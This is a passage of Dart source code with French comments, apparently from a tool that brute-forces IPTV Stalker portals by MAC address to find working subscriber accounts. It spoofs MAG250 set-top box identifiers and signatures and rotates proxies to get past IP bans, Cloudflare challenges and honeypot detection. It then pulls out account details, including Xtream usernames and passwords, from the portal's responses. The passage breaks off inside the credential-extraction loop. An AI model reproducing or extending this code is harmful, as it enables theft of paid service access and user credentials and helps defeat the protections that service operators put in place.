      }
      if (_banCodes.contains(_lastHandshakeCode)) {
        if (proxy == null) _noteBanIp(portalBase, _lastHandshakeCode);
        return {'valid': false, 'reason': 'IP bloquée au handshake (HTTP $_lastHandshakeCode)', 'responseCode': 'BAN_IP'};
      }
      // Challenge 200 non franchi même en UA navigateur : le front (Cloudflare)
      // sert une page de défi au lieu du handshake. On le signale distinctement
      // pour que ce ne soit pas confondu avec un simple "pas de token".
      if (challenge200) {
        final kindLabel = challengeKind == 'js'
            ? 'JS (Just a moment) — non franchissable sans navigateur réel'
            : challengeKind == 'managed'
                ? 'managé/bot-fight — essaie une autre IP/proxy'
                : 'HTML (filtre UA)';
        return {
          'valid': false,
          'reason': 'Challenge Cloudflare 200 non franchi : $kindLabel',
          'responseCode': 'CHALLENGE',
          'challenge_kind': challengeKind,
        };
      }
      final failCode = _lastHandshakeCode > 0 ? _lastHandshakeCode.toString() : 'FAIL';
      return {'valid': false, 'reason': 'Handshake échoué — aucun token obtenu', 'responseCode': failCode};
    }

    // ── Détection honeypot (v6.9.83) ─────────────────────────────────────────
    // RÉACTIVÉE avec seuil 20 (vs 5 à l'origine) : un vrai Stalker ne renvoie
    // JAMAIS le même token à 20 MAC différentes — il génère un token unique
    // par session. Si on observe 20+ répétitions pour le même token sur un
    // portail, c'est quasi-certainement un honeypot. Seuil prudent = pas de
    // faux positif sur un vrai portail. Cas « sentinel token » (UDONTHAVEACCESS
    // etc.) couvert en plus. Résultat : on arrête de perdre du temps sur les
    // portails piégés plutôt que de les classer INVALID un par un via get_profile.
    _notePortalToken(portalBase, token);
    if (_isSentinelToken(token)) {
      return {'valid': false, 'reason': 'honeypot: token sentinelle ($token)', 'responseCode': 'HONEYPOT'};
    }
    if (_isRepeatedFakeToken(portalBase, token)) {
      return {'valid': false, 'reason': 'honeypot: même token servi à toutes les MAC', 'responseCode': 'HONEYPOT'};
    }

    // Si le token a été obtenu via CF/Safari, TOUTE la session doit rester en
    // mode navigateur (sinon Cloudflare rebloque get_profile/account_info).
    final stbHeaders = cfBrowserUa.isNotEmpty
        ? _browserizeHeaders(
            _getMagHeaders(hostEndpoint, serv, cfBrowserUa, macDecode, ids['adid']!, token),
            cfBrowserUa)
        : _getMagHeaders(hostEndpoint, serv,
            methods.firstWhere((m) => m['name'] == successMethod)['ua']!,
            macDecode, ids['adid']!, token);

    // select=device_id — étape V5.2.6 : certains portails l'exigent avant d'accepter le compte.
    try {
      final devSelUrl = '$hostEndpoint?type=stb&action=handshake&token=$token&select=device_id&JsHttpRequest=1-xml';
      await _getWithCurl(devSelUrl, stbHeaders, proxy: proxy)
          .timeout(const Duration(seconds: 2), onTimeout: () => (null, null));
    } catch (_) {}

    // Étape get_profile (protocole Stalker standard).
    // Certains portails stricts refusent account_info sans cette étape.
    // On tente uniquement la variante principale avec un timeout court (3s) ;
    // si elle timeout ou échoue on continue quand même (best-effort).
    final sn = ids['sn_cut']!;
    final devId = ids['device1']!;
    final devId2 = ids['device2']!;
    final sig = ids['signature']!;
    final sigNoPlus = ids['signature_noplus']!;
    final ts = (DateTime.now().millisecondsSinceEpoch ~/ 1000).toString();
    // Metrics riche (syntaxe Lua-like vue sur vrais MAG, utilisée par OvAin).
    // La paire externe est `(…)` et non `{…}` : ce n'est pas du JSON — c'est le
    // format attendu par les portails qui vérifient le header metrics.
    final metricsEnc = Uri.encodeComponent(
      '("mac":"$macDecode","sn":"$sn","model":"${successModel ?? 'MAG250'}","type":"STB","uid":"$devId","random":"")');
    String successProfileVariant = 'aucune';
    try {
      // Timeouts adaptatifs : proxy résidentiel = 500ms-2s de latence → doubler
      final _tV1 = Duration(seconds: proxy != null ? 8 : 3);
      final _tVn = Duration(seconds: proxy != null ? 6 : 2);

      // ── V0 Ippon-mini : auth_second_step=1 + hw_version_2 seul ───────────
      // Portails stricts (Ippon, 301702.com…) acceptent ce payload MINIMAL
      // et rejettent le payload Full. Essayé en premier (le plus léger).
      final v0Url = '$hostEndpoint?type=stb&action=get_profile&auth_second_step=1&hw_version_2=adece2bb1c34aa23affc14565c630e11f6e73ad1&JsHttpRequest=1-xml';
      final (_, pSt0) = await _getWithCurl(v0Url, stbHeaders, proxy: proxy)
          .timeout(_tVn, onTimeout: () => (null, null));
      print('[SHAMMA] get_profile V0(Ippon-mini) -> $pSt0');
      if (pSt0 == 200) {
        successProfileVariant = 'V0 Ippon-mini';
      } else {
      // ── V1 OvAin-style : sig SANS + / metrics / client_type / image 2018 ─
      // Variante utilisée par les portails modernes iPlay/Infinity : payload
      // ultra-réaliste qui imite un vrai MAG250 image 2018 avec metrics Lua.
      final verImg = 'ImageDescription:%200.2.18-r23-250;%20ImageDate:%20Wed%20Aug%2029%2010:49:53%20EEST%202018;%20PORTAL%20version:%205.5.3;%20API%20Version:%20JS%20API%20version:%20343;%20STB%20API%20version:%20146;%20Player%20Engine%20version:%200x58c';
      final v1Url =
          '$hostEndpoint?type=stb&action=get_profile&hd=1'
          '&ver=$verImg'
          '&sn=$sn&stb_type=MAG250&client_type=STB&image_version=2018'
          '&video_out=hdmi&device_id=$devId&device_id2=$devId'
          '&signature=$sigNoPlus&auth_second_step=1'
          '&hw_version=1.7-BD-00&not_valid_token=0&metrics=$metricsEnc'
          '&timestamp=$ts&api_signature=262'
          '&hw_version_2=adece2bb1c34aa23affc14565c630e11f6e73ad1'
          '&JsHttpRequest=1-xml';
      final (_, pSt) = await _getWithCurl(v1Url, stbHeaders, proxy: proxy)
          .timeout(_tV1, onTimeout: () => (null, null));
      print('[SHAMMA] get_profile V1(OvAin-Full, sig sans +) -> $pSt');
      if (pSt == 200) {
        successProfileVariant = 'V1 OvAin-Full (sig sans +)';
      } else {
      // ── V1b Shamma-Full historique : sig AVEC + / image 218 ──────────────
      // Fallback pour les portails qui attendent l'ancienne forme signée.
      final profileUrl =
          '$hostEndpoint?type=stb&action=get_profile&hd=1&num_banks=2&sn=$sn&stb_type=$successModel&image_version=218&auth_second_step=1&hw_version=1.7-BD-00&not_valid_token=0&hw_version_2=$devId&timestamp=$ts&api_signature=262&prehash=$sig&JsHttpRequest=1-xml';
      final (_, pStB) = await _getWithCurl(profileUrl, stbHeaders, proxy: proxy)
          .timeout(_tV1, onTimeout: () => (null, null));
      print('[SHAMMA] get_profile V1b(Shamma-Full, sig avec +) -> $pStB');
      if (pStB == 200) {
        successProfileVariant = 'V1b Shamma-Full (sig avec +)';
      } else {
        final (_, pSt2) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&sn=$sn&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
            .timeout(_tVn, onTimeout: () => (null, null));
        if (pSt2 == 200) {
          successProfileVariant = 'V2 SN seul';
        } else {
          final (_, pSt3) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
              .timeout(_tVn, onTimeout: () => (null, null));
          if (pSt3 == 200) {
            successProfileVariant = 'V3 Bare';
          } else {
            final (_, pSt4) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&sn=$sn&device_id=$devId2&device_id2=$devId2&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                .timeout(_tVn, onTimeout: () => (null, null));
            if (pSt4 == 200) {
              successProfileVariant = 'V4 SN+ID2+ID2';
            } else {
              final (_, pSt5) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&sn=$sn&device_id=$devId&device_id2=$devId&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                  .timeout(_tVn, onTimeout: () => (null, null));
              if (pSt5 == 200) {
                successProfileVariant = 'V5 SN+ID1+ID1';
              } else {
                final (_, pSt6) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&sn=$sn&device_id=$devId&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                    .timeout(_tVn, onTimeout: () => (null, null));
                if (pSt6 == 200) {
                  successProfileVariant = 'V6 SN+ID1';
                } else {
                  final (_, pSt7) = await _getWithCurl('$hostEndpoint?type=stb&action=get_profile&device_id=$devId&device_id2=$devId2&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                      .timeout(_tVn, onTimeout: () => (null, null));
                  if (pSt7 == 200) successProfileVariant = 'V7 ID1+ID2 (sans SN)';
                }
              }
            }
          }
        }
      }
      }
      }
      print('[SHAMMA] get_profile -> $successProfileVariant');
    } catch (_) {}

    // get_localization — optionnel, certains portails l'exigent pour init la session
    try {
      final locUrl = '$hostEndpoint?type=stb&action=get_localization&JsHttpRequest=1-xml';
      await _getWithCurl(locUrl, stbHeaders, proxy: proxy)
          .timeout(Duration(seconds: proxy != null ? 5 : 2), onTimeout: () => (null, null));
    } catch (_) {}

    // get_preload — panels modernes Stalker V5
    try {
      final preloadUrl = '$hostEndpoint?type=stb&action=get_preload&JsHttpRequest=1-xml';
      await _getWithCurl(preloadUrl, stbHeaders, proxy: proxy)
          .timeout(Duration(seconds: proxy != null ? 5 : 2), onTimeout: () => (null, null));
    } catch (_) {}

    // ── Latence : mesurée sur l'appel account_info qui suit (v6.9.36) ─────────
    // Avant : Socket.connect() dédié qui ajoutait 1-5 s par hit sur les serveurs
    // lents (panel-infinity: 3 s rien que pour mesurer). Maintenant on prend
    // le temps réel de la requête account_info — déjà à faire — sans round-trip
    // TCP supplémentaire. Plus rapide, et plus représentatif de la vraie latence
    // perçue (handshake complet, pas juste SYN/ACK).
    int latencyMs = -1;
    final latencySw = Stopwatch()..start();

    try {
      final accountUrl = '$hostEndpoint?type=account_info&action=get_main_info&JsHttpRequest=1-xml';
      final _cto = proxy != null ? 20 : 10; // proxy gratuit = latence 5-10s
      final (accBody, accStatus) = await _getWithCurl(accountUrl, stbHeaders, proxy: proxy, baseTimeout: _cto);
      latencySw.stop();
      latencyMs = latencySw.elapsedMilliseconds;
      print('[SHAMMA] account_info @ $hostEndpoint -> status $accStatus');

      if (accBody == null) {
        return {'valid': false, 'reason': 'Erreur réseau', 'responseCode': 'ERROR'};
      }
      // WAF CHALLENGE : Cloudflare/Imperva/Sucuri HTML au lieu du JSON attendu
      // Code HTTP peut être 200 mais le contenu est une page de challenge → impossible de scanner
      if (HoneypotService.isWafChallenge(accBody, null)) {
        if (proxy == null) _noteBanIp(portalBase, 403);
        return {'valid': false, 'responseCode': 'WAF', 'reason': 'Page de challenge WAF (Cloudflare/Imperva)'};
      }
      // BAN_IP : le serveur/WAF bloque notre IP (code HTTP de blocage)
      if (_banCodes.contains(accStatus)) {
        if (proxy == null) _noteBanIp(portalBase, accStatus ?? 0);
        return {'valid': false, 'responseCode': 'BAN_IP', 'reason': 'IP bloquée (HTTP $accStatus)'};
      }
      // BAN_MAC : HTTP 200 mais le serveur signale que cette MAC est bannie
      // Garder uniquement la détection par string explicite — NE PAS filtrer sur status
      // numérique car certains portails utilisent status=1 pour "actif premium"
      bool _isMacBlocked = false;
      try {
        final _d = jsonDecode(accBody);
        final _js = _d is Map ? (_d['js'] ?? _d) : null;
        if (_js is Map) {
          final st = _js['status']?.toString().toLowerCase() ?? '';
          _isMacBlocked = st == 'blocked' || st == 'banned' || st == 'disabled';
        }
      } catch (_) {}
      if (!_isMacBlocked && accBody.contains('Blocked') && !accBody.contains('"status"')) {
        if (proxy == null) _noteBanIp(portalBase, accStatus ?? 0);
        return {'valid': false, 'responseCode': 'BAN_IP', 'reason': 'IP bloquée (réponse Blocked)'};
      }
      if (_isMacBlocked) {
        return {'valid': false, 'responseCode': 'BAN_MAC', 'reason': 'MAC bannie sur ce serveur'};
      }

      dynamic accountJs;
      try {
        final data = jsonDecode(accBody);
        accountJs = data is Map ? (data['js'] ?? data) : null;
      } catch (_) {}

      if (accountJs is! Map) {
        // account_info vide → tenter le rattrapage Xtream (Figaro & honeypots)
        // get_profile Bare peut encore livrer les creds via play_token.
        final xtResult = await _tryXtreamRattrapage(
          hostEndpoint, stbHeaders, proxy, portalBase, macDecode,
          successMethod, successModel, ids, token,
        );
        if (xtResult != null) return xtResult;
        return {'valid': false, 'reason': 'Compte non exploitable (account_info vide)', 'responseCode': '${accStatus ?? 200}'};
      }

      String expires = _extractExpiryFromJs(accountJs) ?? 'Inconnu';
      if (expires == 'Inconnu') {
        expires = await _deepExtractExpiration(hostEndpoint, stbHeaders, proxy, token: token) ?? 'Inconnu';
      }

      if (expires != 'Inconnu' && _isExpiryPast(expires)) {
        return {'valid': false, 'reason': 'MAC expirée', 'responseCode': 'EXPIRED'};
      }

      // ── Métadonnées compte ────────────────────────────────────────────────
      final _maxConn = (accountJs['max_connections'] ?? accountJs['con_limit'] ?? accountJs['connections_limit'] ?? '').toString().trim();
      final _activeConn = (accountJs['active_cons'] ?? accountJs['active_connections'] ?? '').toString().trim();
      final _isTrial = (accountJs['is_trial'] ?? accountJs['trial'] ?? '').toString().trim();
      final _planName = (accountJs['plan'] ?? accountJs['plan_name'] ?? accountJs['account_package_name']
          ?? accountJs['package'] ?? accountJs['tariff'] ?? accountJs['tariff_name'] ?? '').toString().trim();
      String _createdAt = '';
      for (final ck in ['created_at', 'created', 'registration_date', 'reg_date', 'create_date', 'creation_date']) {
        final v = (accountJs[ck] ?? '').toString().trim();
        if (v.isNotEmpty && v != 'null' && v != '0') { _createdAt = v; break; }
      }
      if (_createdAt.isNotEmpty) {
        final ts = int.tryParse(_createdAt.replaceAll(RegExp(r'[^0-9]'), ''));
        if (ts != null && ts > 1000000000 && ts < 9999999999) {
          final dt = DateTime.fromMillisecondsSinceEpoch(ts * 1000);
          _createdAt = '${dt.day.toString().padLeft(2,'0')}/${dt.month.toString().padLeft(2,'0')}/${dt.year}';
        }
      }

      int liveCount = 0;
      List<String> liveCats = [];
      String genreId = '3';
      for (final ep in [
        '$hostEndpoint?type=itv&action=get_genres&JsHttpRequest=1-xml',
        '$hostEndpoint?type=itv&action=get_all_channels&JsHttpRequest=1-xml',
        '$hostEndpoint?action=get_categories&type=itv&JsHttpRequest=1-xml',
        '$hostEndpoint?type=itv&action=get_categories&JsHttpRequest=1-xml',
      ]) {
        try {
          final (body, st) = await _getWithCurl(ep, stbHeaders, proxy: proxy, baseTimeout: proxy != null ? 20 : 10);
          print('[SHAMMA] itv-genres @ $ep -> status $st body=${body != null ? (body.length > 200 ? body.substring(0, 200) : body) : null}');
          if (st != 200 || body == null) continue;
          final data = jsonDecode(body);
          final list = _parseGenreList(data).where((g) => g is Map && g['id'].toString() != '*' && g['id'].toString().isNotEmpty).toList();
          print('[SHAMMA] itv-genres @ $ep -> ${list.length} genres apres filtre');
          if (list.isEmpty) continue;
          liveCount = list.length;
          genreId = list.first['id'].toString();
          liveCats = _titlesFromList(list);
          break;
        } catch (e) {
          print('[SHAMMA] itv-genres @ $ep -> EXCEPTION $e');
          continue;
        }
      }

      Future<(int, List<String>)> fetchCategories(String urlType) async {
        for (final ep in [
          '$hostEndpoint?type=$urlType&action=get_categories&JsHttpRequest=1-xml',
          '$hostEndpoint?action=get_categories&type=$urlType&JsHttpRequest=1-xml',
        ]) {
          try {
            final (body, st) = await _getWithCurl(ep, stbHeaders, proxy: proxy, baseTimeout: proxy != null ? 20 : 10);
            if (st != 200 || body == null) continue;
            final data = jsonDecode(body);
            final list = _parseGenreList(data).where((c) => c is Map && c['id'].toString() != '*' && c['id'].toString().isNotEmpty).toList();
            if (list.isEmpty) continue;
            return (list.length, _titlesFromList(list));
          } catch (_) {
            continue;
          }
        }
        return (0, <String>[]);
      }

      final vodResult = await fetchCategories('vod');
      int vodCount = vodResult.$1;
      final vodCats = vodResult.$2;
      final seriesResult = await fetchCategories('series');
      int seriesCount = seriesResult.$1;
      final seriesCats = seriesResult.$2;

      print('[SHAMMA] $macDecode : live=$liveCount vod=$vodCount series=$seriesCount exp=$expires');

      // ── Fallback get_all_channels + get_ordered_list sur endpoints alternatifs ─
      // Certains portails (ex: 301701.xyz) répondent au handshake sur /portal.php
      // mais servent le CONTENU uniquement sur /server/load.php. On teste les 2
      // endpoints + 2 actions pour maximiser la détection.
      int _fallbackBodies = 0; // réponses non-null reçues pendant le fallback
      if (liveCount == 0 && vodCount == 0 && seriesCount == 0) {
        print('[SHAMMA] $macDecode : 0 genres, tentative get_all_channels/get_ordered_list ...');
        try {
          int _parseTotalEarly(String? body) {
            if (body == null) return 0;
            try {
              final d = jsonDecode(body);
              final js = d is Map ? (d['js'] is Map ? d['js'] : d) : null;
              if (js is Map) {
                for (final k in ['total_items', 'total', 'count', 'total_count', 'max_page_items']) {
                  final v = js[k];
                  if (v != null) { final n = int.tryParse(v.toString()); if (n != null && n > 0) return n; }
                }
                final data = js['data'];
                if (data is List && data.isNotEmpty) return data.length;
              }
            } catch (_) {}
            return 0;
          }

          // Construire la liste des endpoints à tester : hostEndpoint actuel +
          // alternative /server/load.php si on est sur /portal.php (et inverse).
          final endpointsToTry = <String>[hostEndpoint];
          try {
            final uri = Uri.parse(hostEndpoint);
            final base = '${uri.scheme}://${uri.authority}';
            if (hostEndpoint.endsWith('/portal.php') || hostEndpoint.endsWith('/c/portal.php')) {
              endpointsToTry.add('$base/server/load.php');
            } else if (hostEndpoint.endsWith('/server/load.php')) {
              endpointsToTry.add('$base/portal.php');
              endpointsToTry.add('$base/c/portal.php');
            }
          } catch (_) {}

          int fbLive = 0, fbVod = 0, fbSeries = 0;
          int bodiesAnswered = 0; // nombre de réponses non-null (anti-timeout proxy)
          for (final ep in endpointsToTry) {
            // Tester get_all_channels (plus universel pour live) + get_ordered_list
            final r = await Future.wait([
              _getWithCurl('$ep?type=itv&action=get_all_channels&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                  .timeout(const Duration(seconds: 10), onTimeout: () => (null, null)),
              _getWithCurl('$ep?type=itv&action=get_ordered_list&genre=*&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                  .timeout(const Duration(seconds: 8), onTimeout: () => (null, null)),
              _getWithCurl('$ep?type=vod&action=get_ordered_list&genre=*&sortby=added&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                  .timeout(const Duration(seconds: 8), onTimeout: () => (null, null)),
              _getWithCurl('$ep?type=series&action=get_ordered_list&genre=*&sortby=added&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
                  .timeout(const Duration(seconds: 8), onTimeout: () => (null, null)),
            ]);
            for (final body in [r[0].$1, r[1].$1, r[2].$1, r[3].$1]) {
              if (body != null && body.isNotEmpty) bodiesAnswered++;
            }
            final liveAll  = _parseTotalEarly(r[0].$1);
            final liveOrd  = _parseTotalEarly(r[1].$1);
            fbLive = max(fbLive, max(liveAll, liveOrd));
            fbVod = max(fbVod, _parseTotalEarly(r[2].$1));
            fbSeries = max(fbSeries, _parseTotalEarly(r[3].$1));
            print('[SHAMMA] $macDecode : ep=$ep live=$fbLive vod=$fbVod series=$fbSeries bodiesAnswered=$bodiesAnswered');
            if (fbLive > 0 || fbVod > 0 || fbSeries > 0) break;
          }
          print('[SHAMMA] $macDecode : get_ordered_list fallback -> live=$fbLive vod=$fbVod series=$fbSeries (bodiesAnswered=$bodiesAnswered)');
          if (fbLive > 0 || fbVod > 0 || fbSeries > 0) {
            liveCount = fbLive;
            vodCount = fbVod;
            seriesCount = fbSeries;
          }
          // Mémoriser pour la décision finale : si au moins 2 réponses JSON
          // ont été reçues et que tout est à 0, c'est un VRAI vide (honeypot),
          // pas un échec de proxy.
          _fallbackBodies = bodiesAnswered;
        } catch (e) {
          print('[SHAMMA] $macDecode : get_ordered_list fallback EXCEPTION $e');
        }
      }

      final _noContent = liveCount == 0 && vodCount == 0 && seriesCount == 0;
      final _expUnknown = expires == 'Inconnu' || expires.isEmpty;

      // ── Rattrapage Xtream via player_api.php ───────────────────────────────
      // Certains portails (Figaro/panel-infinity/301701.xyz) exposent le MAG en
      // façade mais le VRAI backend est Xtream. On extrait user/pass depuis le
      // compte MAG puis on valide via player_api.php. Si ça répond user_info
      // avec exp future + max_cons, c'est un VRAI hit.
      //
      // Clé : Figaro renvoie les creds dans play_token au format
      // "XXX:TS:.domain:80/USER/PASS/channel_id" et dans password direct.
      // Le champ login est vide → extraire USER depuis play_token.
      if (_noContent || _expUnknown) {
        final xtResult = await _tryXtreamRattrapage(
          hostEndpoint, stbHeaders, proxy, portalBase, macDecode,
          successMethod, successModel, ids, token,
        );
        if (xtResult != null) return xtResult;
      }

      // Fake-hit guard : exp Inconnu + 0/0/0 → rejeter, même via proxy.
      // Les vrais hits ont au moins 1 chaîne OU une date d'expiration réelle.
      // Sans proxy : 0 catégorie ET 0 items dans get_ordered_list = compte vraiment vide.
      // Avec proxy : si on a reçu au moins 2 réponses JSON du fallback, on sait que
      // c'est vraiment 0 (pas un proxy en timeout). Dans ce cas on rejette aussi.
      if (_noContent && (proxy == null || _fallbackBodies >= 2)) {
        print('[SHAMMA] $macDecode : token OK mais 0 contenu + ${_fallbackBodies} bodies -> Compte vide/honeypot');
        return {'valid': false, 'reason': 'Compte vide (0 Live / 0 VOD / 0 Séries)', 'responseCode': '200'};
      }
      // Encore plus strict : pas d'exp ET 0 contenu même si le proxy a tout raté
      if (_noContent && _expUnknown) {
        print('[SHAMMA] $macDecode : 0 contenu + exp Inconnu -> fake hit');
        return {'valid': false, 'reason': 'Compte vide, expiration inconnue', 'responseCode': '200'};
      }
      if (_noContent) {
        print('[SHAMMA] $macDecode : token OK, 0 contenu via proxy -> HIT_AUTH');
      } else {
        print('[SHAMMA] $macDecode : >>> HIT <<< ($liveCount live / $vodCount vod / $seriesCount series)');
      }

      String? idChaine;
      String? realCmd;
      try {
        // genre=* est un fallback universel si genreId spécifique retourne vide
        final genreIdFinal = genreId.isNotEmpty ? genreId : '*';
        for (final gId in [genreIdFinal, if (genreIdFinal != '*') '*']) {
        final channelsUrl = '$hostEndpoint?type=itv&action=get_ordered_list&genre=$gId&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml';
        final (chBody, _) = await _getWithCurl(channelsUrl, stbHeaders, proxy: proxy);
        final chText = chBody ?? '';
        if (!chText.contains('localhost') && !chText.contains('AD_Puree') && chText.contains('"cmd":"')) {
          final m = RegExp(r'"cmd"\s*:\s*"([^"]+)"').firstMatch(chText);
          if (m != null) { realCmd = m.group(1)!.replaceAll(r'\/', '/'); break; }
        } else {
          try {
            final chData = jsonDecode(chText);
            final jsNode = chData is Map ? chData['js'] : null;
            if (jsNode is Map && jsNode['data'] is List && (jsNode['data'] as List).isNotEmpty) {
              idChaine = jsNode['data'][0]['id'].toString(); break;
            } else if (jsNode is List && jsNode.isNotEmpty) {
              idChaine = jsNode[0]['id'].toString(); break;
            }
          } catch (_) {
            final m2 = RegExp(r'"id"\s*:\s*"?(\d+)"?').firstMatch(chText);
            if (m2 != null) idChaine = m2.group(1);
          }
        }
        } // fin for genre fallback
      } catch (_) {}

      // ── Fallback UA iPhone pour get_ordered_list ────────────────────────────
      // Certains portails ignorent le MAG UA sur cet endpoint et renvoient {"js":[]}.
      // L'iPhone UA débloque la réponse sur ces portails.
      if (realCmd == null && idChaine == null) {
        try {
          final iphoneHeaders = Map<String, String>.from(stbHeaders)
            ..['User-Agent'] = _iphoneUa;
          final genreIdFinal = genreId.isNotEmpty ? genreId : '*';
          for (final gId in [genreIdFinal, '*']) {
            final url = '$hostEndpoint?type=itv&action=get_ordered_list&genre=$gId&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml';
            final (chBody, _) = await _getWithCurl(url, iphoneHeaders, proxy: proxy);
            final chText = chBody ?? '';
            if (chText.contains('"cmd":"')) {
              final m = RegExp(r'"cmd"\s*:\s*"([^"]+)"').firstMatch(chText);
              if (m != null) { realCmd = m.group(1)!.replaceAll(r'\/', '/'); break; }
            } else {
              try {
                final chData = jsonDecode(chText);
                final jsNode = chData is Map ? chData['js'] : null;
                if (jsNode is Map && jsNode['data'] is List && (jsNode['data'] as List).isNotEmpty) {
                  idChaine = jsNode['data'][0]['id'].toString(); break;
                } else if (jsNode is List && jsNode.isNotEmpty) {
                  idChaine = jsNode[0]['id'].toString(); break;
                }
              } catch (_) {}
            }
          }
          print('[SHAMMA] iPhone UA fallback get_ordered_list -> cmd=$realCmd id=$idChaine');
        } catch (_) {}
      }

      if (realCmd == null && idChaine != null) {
        try {
          final createLinkUrl = '$hostEndpoint?type=itv&action=create_link&cmd=ffmpeg%20http://localhost/ch/${idChaine}_&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml';
          final (linkBody, _) = await _getWithCurl(createLinkUrl, stbHeaders, proxy: proxy);
          final linkText = linkBody ?? '';
          try {
            final linkData = jsonDecode(linkText);
            final js = linkData is Map ? linkData['js'] : null;
            realCmd = (js is Map ? js['cmd']?.toString() : null) ?? '';
          } catch (_) {}
          if (realCmd == null || realCmd.isEmpty) {
            final m3 = RegExp(r'"cmd"\s*:\s*"([^"]+)"').firstMatch(linkText);
            if (m3 != null) realCmd = m3.group(1)!.replaceAll(r'\/', '/');
          }
        } catch (_) {}
      }

      final fluxUrl = _parseMagCmd(realCmd ?? '');
      String fluxStatus = 'N/A';
      if (fluxUrl.isNotEmpty) {
        try {
          final (_, fluxCode) = await _getWithCurl(fluxUrl, stbHeaders, proxy: proxy, baseTimeout: 8);
          fluxStatus = fluxCode != null ? '$fluxCode' : 'ERR';
        } catch (_) {
          fluxStatus = 'ERR';
        }
      }

      // ── Nombre total de chaînes (total_items depuis get_ordered_list) ────────
      // IMPORTANT : liveCount/vodCount/seriesCount depuis get_genres/get_categories
      // sont le nombre de BOUQUETS, PAS le nombre de chaînes/films. On interroge
      // get_ordered_list qui renvoie total_items (le vrai nombre d'items).
      // Exception : si liveCats est vide et liveCount > 0, c'est que le fallback
      // get_all_channels/get_ordered_list a déjà rempli liveCount avec le total
      // → on garde cette valeur comme totalItems.
      int liveTotalItems = liveCats.isEmpty ? liveCount : 0;
      int vodTotalItems = vodCats.isEmpty ? vodCount : 0;
      int seriesTotalItems = seriesCats.isEmpty ? seriesCount : 0;
      try {
        int _parseTotal(String? body) {
          if (body == null) return 0;
          try {
            final d = jsonDecode(body);
            final js = d is Map ? (d['js'] is Map ? d['js'] : d) : null;
            if (js is Map) {
              for (final k in ['total_items', 'total', 'count', 'total_count']) {
                final v = js[k];
                if (v != null) { final n = int.tryParse(v.toString()); if (n != null && n > 0) return n; }
              }
            }
          } catch (_) {}
          return 0;
        }
        final r = await Future.wait([
          _getWithCurl('$hostEndpoint?type=itv&action=get_ordered_list&genre=*&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
              .timeout(const Duration(seconds: 5), onTimeout: () => (null, null)),
          _getWithCurl('$hostEndpoint?type=vod&action=get_ordered_list&genre=*&sortby=added&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
              .timeout(const Duration(seconds: 5), onTimeout: () => (null, null)),
          _getWithCurl('$hostEndpoint?type=series&action=get_ordered_list&genre=*&sortby=added&p=1&JsHttpRequest=1-xml', stbHeaders, proxy: proxy)
              .timeout(const Duration(seconds: 5), onTimeout: () => (null, null)),
        ]);
        // max() pour conserver la valeur fallback si get_ordered_list échoue
        // (timeout, body null, pas de clé total_items dans la réponse).
        liveTotalItems = max(liveTotalItems, _parseTotal(r[0].$1));
        vodTotalItems  = max(vodTotalItems, _parseTotal(r[1].$1));
        seriesTotalItems = max(seriesTotalItems, _parseTotal(r[2].$1));
      } catch (_) {}

      String? userVal;
      String? passVal;
      try {
        // Cherche dans accountJs ET ses sous-objets connus (panneaux Xtream
        // comme panel-infinity stockent les credentials dans un nœud séparé).
        final mapsToSearch = <dynamic>[accountJs];
        for (final sub in ['xtream', 'xtream_info', 'api', 'account', 'credentials', 'info', 'data', 'user_info']) {
          final obj = accountJs[sub];
          if (obj is Map) mapsToSearch.add(obj);
        }
        for (final map in mapsToSearch) {
          if (map is! Map) continue;
          for (final uk in ['login', 'username', 'user', 'name', 'xtream_login', 'xtream_user', 'api_login', 'xmltv_login', 'api_user']) {
            final v = (map[uk] ?? '').toString().trim();
            if (v.isNotEmpty && v != 'null' && v != '0') { userVal = v; break; }
          }
          if (userVal != null) break;
        }
        for (final map in mapsToSearch) {
          if (map is! Map) continue;
          for (final pk in ['password', 'pass', 'passwd', 'pwd', 'xtream_password', 'xtream_pass', 'api_password', 'api_pass', 'xmltv_pass']) {
            final v = (map[pk] ?? '').toString().trim();
            if (v.isNotEmpty && v != 'null' && v != '0') { passVal = v; break; }
          }
          if (passVal != null) break;
        }
      } catch (_) {}

      // Fallback : get_profile contient parfois les credentials Xtream
      // quand get_main_info ne les expose pas.
      if (userVal == null || passVal == null) {
        try {
          final profileUrl = '$hostEndpoint?type=stb&action=get_profile&auth_second_step=1&JsHttpRequest=1-xml';
          final (profileBody, profileSt) = await _getWithCurl(profileUrl, stbHeaders, proxy: proxy);
          if (profileSt == 200 && profileBody != null) {
            dynamic profileJs;
            try {
              final d = jsonDecode(profileBody);
              profileJs = d is Map ? (d['js'] ?? d) : null;
            } catch (_) {}
            if (profileJs is Map) {
              final pMaps = <dynamic>[profileJs];
              for (final sub in ['xtream', 'xtream_info', 'api', 'account', 'credentials', 'info', 'data', 'user_info']) {
                final obj = profileJs[sub];
                if (obj is Map) pMaps.add(obj);
              }
              for (final map in pMaps) {
                if (map is! Map || userVal != null) continue;
                for (final uk in ['login', 'username', 'user', 'name', 'xtream_login', 'xtream_user', 'api_login']) {
                  final v = (map[uk] ?? '').toString().trim();
                  if (v.isNotEmpty && v != 'null' && v != '0') { userVal = v; break; }
                }
              }
              for (final map in pMaps) {
                if (map is! Map || passVal != null) continue;
                for (final pk in ['password', 'pass', 'passwd', 'pwd', 'xtream_password', 'xtream_pass', 'api_pass']) {
